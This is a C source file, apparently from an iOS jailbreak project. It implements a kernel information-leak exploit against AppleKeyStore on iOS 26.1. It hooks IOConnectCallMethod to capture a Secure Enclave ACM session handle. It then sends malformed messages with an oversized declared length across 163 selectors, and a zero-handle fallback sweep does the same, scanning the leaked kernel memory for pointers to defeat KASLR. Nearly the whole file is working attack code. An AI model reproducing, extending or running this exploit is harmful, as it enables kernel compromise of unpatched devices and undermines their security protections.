// jb_aks.c — AppleKeyStore surface probe (CVE-2026-65343, OOB read ->
// KASLR defeat). The only open media door on 23B85 is AKS (open=0 from
// the sandbox; every AGX/ANE/AVD class returned kIOReturnUnsupported).
//
// The bug lives in _LibSer_SEPControl_Deserialize: it publishes
// (payload_ptr, declared_length) without checking declared_length <=
// remaining, so declared_length=0x800 makes the driver copyout ~0x7E8
// bytes past the kernel ACM message buffer into the user output. Fixed
// in 26.6.1 (23G83), live on 26.1 (23B85).
//
// Chain:
//   1. capture a real ACM session handle by intercepting the in-process
//      IOConnectCallMethod() that Security.framework makes while signing
//      with a Secure Enclave key (DYLD_INTERPOSE, __DATA,__interpose);
//   2. replay each AKS selector with declared_length=0x800 and scan the
//      output for 0xfffffff0xxxxxxxx kernel pointers -> KASLR slide.
//
// This file is a probe (does the primitive exist here?), exactly like
// jb_ave2.c is for AVE2. It reports gate results; it never claims a
// kread/kwrite it does not have.
//
// The Secure-Enclave trigger itself lives in jb_aks_se.m (Objective-C,
// Security.framework): this file is pure C and only exposes the capture
// gates + probe. The interpose table is static data in THIS image, so
// no runtime write to any __DATA_CONST page is needed (fishhook would
// SIGBUS on 26.x).
//
// FILL: no public weaponized PoC. The zero-handle fallback sweep in the
// published PoC targets 26.6 and relies on ACM validation passing with
// an all-zero handle. On 23B85 AKS opens from the sandbox (open=0), so
// the sweep is worth a read-only try: worst case every selector rejects
// the zero handle and nothing leaks.

#include <stdint.h>
#include <string.h>
#include <stdio.h>
#include <dlfcn.h>
#include <mach/mach.h>
#include <CoreFoundation/CoreFoundation.h>
#include "jb_proto.h"

/* ---- IOKit via dlsym ------------------------------------------------ */
typedef kern_return_t (*jb_ioctc_fn)(
    mach_port_t, uint32_t,
    const uint64_t *, uint32_t,
    const void *, size_t,
    uint64_t *, uint32_t *,
    void *, size_t *);

static jb_ioctc_fn g_real_ioctc;

typedef CFMutableDictionaryRef (*jb_matching_fn)(const char *);
typedef mach_port_t (*jb_get_svc_fn)(mach_port_t, CFDictionaryRef);
typedef kern_return_t (*jb_open_fn)(mach_port_t, mach_port_t, uint32_t,
                                    mach_port_t *);
typedef kern_return_t (*jb_close_fn)(mach_port_t);

static jb_matching_fn g_matching;
static jb_get_svc_fn   g_get_svc;
static jb_open_fn      g_iosvc_open;
static jb_close_fn     g_iosvc_close;

// Interpose needs a declared symbol to take its address; we do not
// include IOKit.h (the only IOKit use here is via dlsym). This matches
// the real ABI exactly.
extern kern_return_t IOConnectCallMethod(
    mach_port_t conn, uint32_t selector,
    const uint64_t *input, uint32_t inputCnt,
    const void *inputStruct, size_t inputStructCnt,
    uint64_t *output, uint32_t *outputCnt,
    void *outputStruct, size_t *outputStructCnt);

static int aks_resolve(void)
{
    if (g_real_ioctc && g_matching) return 1;
    void *h = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                     RTLD_LAZY | RTLD_GLOBAL);
    if (!g_real_ioctc)
        g_real_ioctc = (jb_ioctc_fn)dlsym(RTLD_DEFAULT, "IOConnectCallMethod");
    if (!g_matching)
        g_matching = (jb_matching_fn)dlsym(RTLD_DEFAULT, "IOServiceMatching");
    if (!g_get_svc)
        g_get_svc = (jb_get_svc_fn)dlsym(RTLD_DEFAULT,
                                         "IOServiceGetMatchingService");
    if (!g_iosvc_open)
        g_iosvc_open = (jb_open_fn)dlsym(RTLD_DEFAULT, "IOServiceOpen");
    if (!g_iosvc_close)
        g_iosvc_close = (jb_close_fn)dlsym(RTLD_DEFAULT, "IOServiceClose");
    (void)h;
    return g_real_ioctc && g_matching && g_get_svc && g_iosvc_open &&
           g_iosvc_close;
}

/* ---- ACM handle capture via DYLD_INTERPOSE -------------------------- */
#if !defined(DYLD_INTERPOSE)
#define DYLD_INTERPOSE(_replacement, _replacee)                          \
    __attribute__((used))                                                 \
    static struct { const void *replacement; const void *replacee; }     \
    _interpose_##_replacee                                                \
    __attribute__((section("__DATA,__interpose"))) = {                   \
        (const void *)(unsigned long)&(_replacement),                    \
        (const void *)(unsigned long)&(_replacee)                        \
    };
#endif

static volatile int          g_capture_armed;
static volatile int          g_capture_done;
static volatile uint32_t     g_cap_conn;
static uint8_t               g_cap_handle[16];

void jb_aks_arm(void)
{
    g_capture_armed = 1;
    g_capture_done = 0;
    g_cap_conn = 0;
    memset(g_cap_handle, 0, 16);
    __asm__ __volatile__("dmb ish" ::: "memory");
}

void jb_aks_disarm(void)
{
    g_capture_armed = 0;
    __asm__ __volatile__("dmb ish" ::: "memory");
}

int jb_aks_capture_done(void)
{
    return g_capture_done;
}

uint32_t jb_aks_cap_conn(void)
{
    return g_cap_conn;
}

void jb_aks_cap_handle(uint8_t out[16])
{
    memcpy(out, g_cap_handle, 16);
}

static kern_return_t jb_aks_ioctc_hook(
    mach_port_t conn, uint32_t sel,
    const uint64_t *scalin, uint32_t scalin_cnt,
    const void *structin, size_t structin_sz,
    uint64_t *scalout, uint32_t *scalout_cnt,
    void *structout, size_t *structout_sz)
{
    if (g_capture_armed && !g_capture_done && structin &&
        structin_sz >= 16) {
        const uint8_t *hdr = (const uint8_t *)structin;
        int nonzero = 0;
        for (int k = 0; k < 16; k++) if (hdr[k]) { nonzero = 1; break; }
        if (nonzero) {
            g_cap_conn = (uint32_t)conn;
            memcpy(g_cap_handle, hdr, 16);
            __asm__ __volatile__("dmb ish" ::: "memory");
            g_capture_done = 1;
        }
    }
    if (!g_real_ioctc) return KERN_FAILURE;
    return g_real_ioctc(conn, sel, scalin, scalin_cnt,
                        structin, structin_sz,
                        scalout, scalout_cnt,
                        structout, structout_sz);
}

DYLD_INTERPOSE(jb_aks_ioctc_hook, IOConnectCallMethod)

/* ---- probe ---------------------------------------------------------- */
#define AKS_OUTBUF_SZ  0x2000
#define AKS_FILL_BYTE  0xBBu
#define AKS_DECLARED   0x0800u

static int looks_like_kptr(uint64_t v)
{
    return ((v >> 32) == 0xfffffff0ULL) && (v & 0xffffffffULL) != 0;
}

static int aks_probe_selector(mach_port_t conn, const uint8_t handle[16],
                              uint32_t sel, uint64_t *slide_out,
                              uint32_t *kr_out, uint32_t *nonfill_out,
                              uint64_t *scal_out)
{
    uint8_t msg[28];
    memset(msg, 0, sizeof msg);
    memcpy(msg, handle, 16);
    uint32_t decl = AKS_DECLARED;
    memcpy(msg + 24, &decl, 4);

    static uint8_t outbuf[AKS_OUTBUF_SZ];
    memset(outbuf, AKS_FILL_BYTE, AKS_OUTBUF_SZ);
    size_t outsz = AKS_OUTBUF_SZ;
    uint64_t scalo[8] = {0};
    uint32_t scaln = 8;

    kern_return_t kr = g_real_ioctc(conn, sel, NULL, 0, msg, sizeof msg,
                                    scalo, &scaln, outbuf, &outsz);
    if (kr_out) *kr_out = (uint32_t)kr;
    // Many AKS selectors return their value in SCALARS, not structout
    // (e.g. keybag getters: scalarOutSize=1). The old probe only scanned
    // structout, so `OK sel=1/16 used=0` could still hide a live scalar.
    if (scal_out) {
        *scal_out = 0;
        for (uint32_t i = 0; i < scaln && i < 8; i++)
            if (scalo[i]) { *scal_out = scalo[i]; break; }
    }

    int nonfill = 0;
    for (int i = 0; i < AKS_OUTBUF_SZ; i++)
        if (outbuf[i] != AKS_FILL_BYTE) nonfill++;
    if (nonfill_out) *nonfill_out = (uint32_t)nonfill;

    if (nonfill == 0 && outsz == AKS_OUTBUF_SZ) return 0;

    int found = 0;
    for (size_t i = 0; i + 8 <= outsz; i += 8) {
        uint64_t v = 0;
        memcpy(&v, outbuf + i, 8);
        if (looks_like_kptr(v)) found++;
    }
    // Actual output length, capped: the driver's copyout may leave
    // outsz larger than the bytes actually touched (fill byte scan
    // decides what really changed).
    if (nonfill_out && *nonfill_out) {
        uint32_t used = 0;
        for (int i = AKS_OUTBUF_SZ - 1; i >= 0; i--)
            if (outbuf[i] != AKS_FILL_BYTE) { used = (uint32_t)(i + 1); break; }
        if (used) *nonfill_out = used;   // reuse the slot: last touched byte
    }
    if (slide_out && found && !*slide_out) {
        // First kptr's low 12 bits rarely match a known static offset, so
        // a slide from a single pointer is unreliable. Just surface the
        // fact that pointers leaked; slide derivation stays a later step.
        *slide_out = 1;   // marker: found, not yet computed
    }
    return found;
}

/* ---- zero-handle fallback sweep (read-only) ------------------------- */
// The 26.6 PoC uses this when the interpose capture fails. On 23B85 the
// AKS user client opens from the sandbox, so try selectors 1..163 with an
// all-zero ACM handle. Pure read: worst case every selector rejects.
// Every selector's kern_return and fill-change count are tallied so the
// log can tell "rejected" from "call never delivered".
// v16: also record WHICH selectors answered KERN_SUCCESS (kr ok) and
// what the actual "other" codes were, so `kr ok=2` is not a dead end.
// struct aks_selrec lives in jb_proto.h (shared with the launcher).
#define AKS_OKREC_MAX 32
#define AKS_OTHER_MAX 16

static struct aks_selrec g_okrec[AKS_OKREC_MAX];
static uint32_t g_okcnt;
static struct aks_selrec g_other[AKS_OTHER_MAX];
static uint32_t g_othercnt;

static void aks_tally(struct jb_aks_info *info, uint32_t sel, uint32_t kr,
                      uint32_t nf, uint64_t scalo)
{
    // group by code: 0 = success (something answered), 5 = KERN_FAILURE,
    // 4 = invalid argument, 0xe00002xx = IOKit errors.
    if (kr == 0) {
        info->kr_ok++;
        if (g_okcnt < AKS_OKREC_MAX) {
            g_okrec[g_okcnt].sel = sel;
            g_okrec[g_okcnt].kr = kr;
            g_okrec[g_okcnt].used = nf;
            g_okrec[g_okcnt].scal = scalo;
            g_okcnt++;
        }
    } else if (kr == 0xe00002c7 || kr == 0xe00002e2 ||
               kr == 0xe00002c2 || kr == 0xe00002c3) {
        info->kr_iokit++;
    } else if (kr == 5) {
        info->kr_fail++;
    } else {
        info->kr_other++;
        if (g_othercnt < AKS_OTHER_MAX) {
            g_other[g_othercnt].sel = sel;
            g_other[g_othercnt].kr = kr;
            g_other[g_othercnt].used = nf;
            g_othercnt++;
        }
    }
    if (nf) info->sel_changed++;
    info->kr_last = kr;
}

static int aks_sweep_zero(struct jb_aks_info *info)
{
    CFMutableDictionaryRef m = g_matching("AppleKeyStore");
    if (!m) return -3;
    mach_port_t svc = g_get_svc(MACH_PORT_NULL, m);
    if (!svc) return -4;
    mach_port_t conn = MACH_PORT_NULL;
    kern_return_t kr = g_iosvc_open(svc, mach_task_self(), 0, &conn);
    if (kr != KERN_SUCCESS || !conn) {
        info->probe_kr = (uint32_t)kr;
        return -5;
    }

    g_okcnt = 0;
    g_othercnt = 0;
    static const uint8_t zero_handle[16] = {0};
    info->conn = (uint32_t)conn;
    for (uint32_t sel = 1; sel <= 163; sel++) {
        uint64_t slide = 0;
        uint32_t krn = 0, nf = 0;
        uint64_t scalo = 0;
        int n = aks_probe_selector(conn, zero_handle, sel, &slide,
                                   &krn, &nf, &scalo);
        aks_tally(info, sel, krn, nf, scalo);
        if (n > 0) {
            info->kptrs += (uint32_t)n;
            info->outsz = nf;   // last touched byte for the leaking one
            if (!info->first_sel) info->first_sel = sel;
        }
        if (info->kptrs && slide) break;
    }
    // copy the records into the info struct
    if (g_okcnt > AKS_OKREC_MAX) g_okcnt = AKS_OKREC_MAX;
    if (g_othercnt > AKS_OTHER_MAX) g_othercnt = AKS_OTHER_MAX;
    info->okcnt = g_okcnt;
    info->othercnt = g_othercnt;
    for (uint32_t i = 0; i < g_okcnt; i++)
        info->okrec[i] = g_okrec[i];
    for (uint32_t i = 0; i < g_othercnt; i++)
        info->other[i] = g_other[i];
    info->probe_kr = info->kr_last;
    g_iosvc_close(conn);
    return 0;
}

int jb_aks_probe(struct jb_aks_info *info)
{
    if (!info) return -1;
    memset(info, 0, sizeof *info);

    if (!aks_resolve()) return -2;
    info->resolve_ok = 1;

    // 1. SE trigger: does Security.framework talk to AKS in-process?
    //    On a real device the SE path usually goes through ctkd/XPC and
    //    the interpose sees nothing.
    int se_ok = jb_aks_se_trigger();
    info->se_key_ok = (uint32_t)(se_ok != 0);
    info->capture_done = jb_aks_capture_done();
    info->conn = jb_aks_cap_conn();
    if (info->capture_done) {
        uint8_t h[16];
        jb_aks_cap_handle(h);
        for (int i = 0; i < 16; i++)
            snprintf(info->handle_hex + i * 2, 3, "%02x", h[i]);
        // probe with the real handle
        uint64_t slide = 0;
        uint32_t kptrs = 0;
        for (uint32_t sel = 1; sel <= 163; sel++) {
            uint32_t krn = 0, nf = 0;
            uint64_t scalo = 0;
            int n = aks_probe_selector((mach_port_t)info->conn, h, sel,
                                       &slide, &krn, &nf, &scalo);
            aks_tally(info, sel, krn, nf, scalo);
            kptrs += (uint32_t)n;
            if (kptrs && slide) break;
        }
        info->kptrs = kptrs;
        info->okcnt = g_okcnt;
        info->othercnt = g_othercnt;
        for (uint32_t i = 0; i < g_okcnt; i++)
            info->okrec[i] = g_okrec[i];
        for (uint32_t i = 0; i < g_othercnt; i++)
            info->other[i] = g_other[i];
        return 0;
    }

    // 2. capture failed: try the read-only zero-handle sweep. AKS opens
    //    from the sandbox on 23B85, so this is the honest next gate.
    int rc = aks_sweep_zero(info);
    if (rc != 0) return rc;
    return info->kptrs ? 0 : (se_ok ? 1 : 3);
}
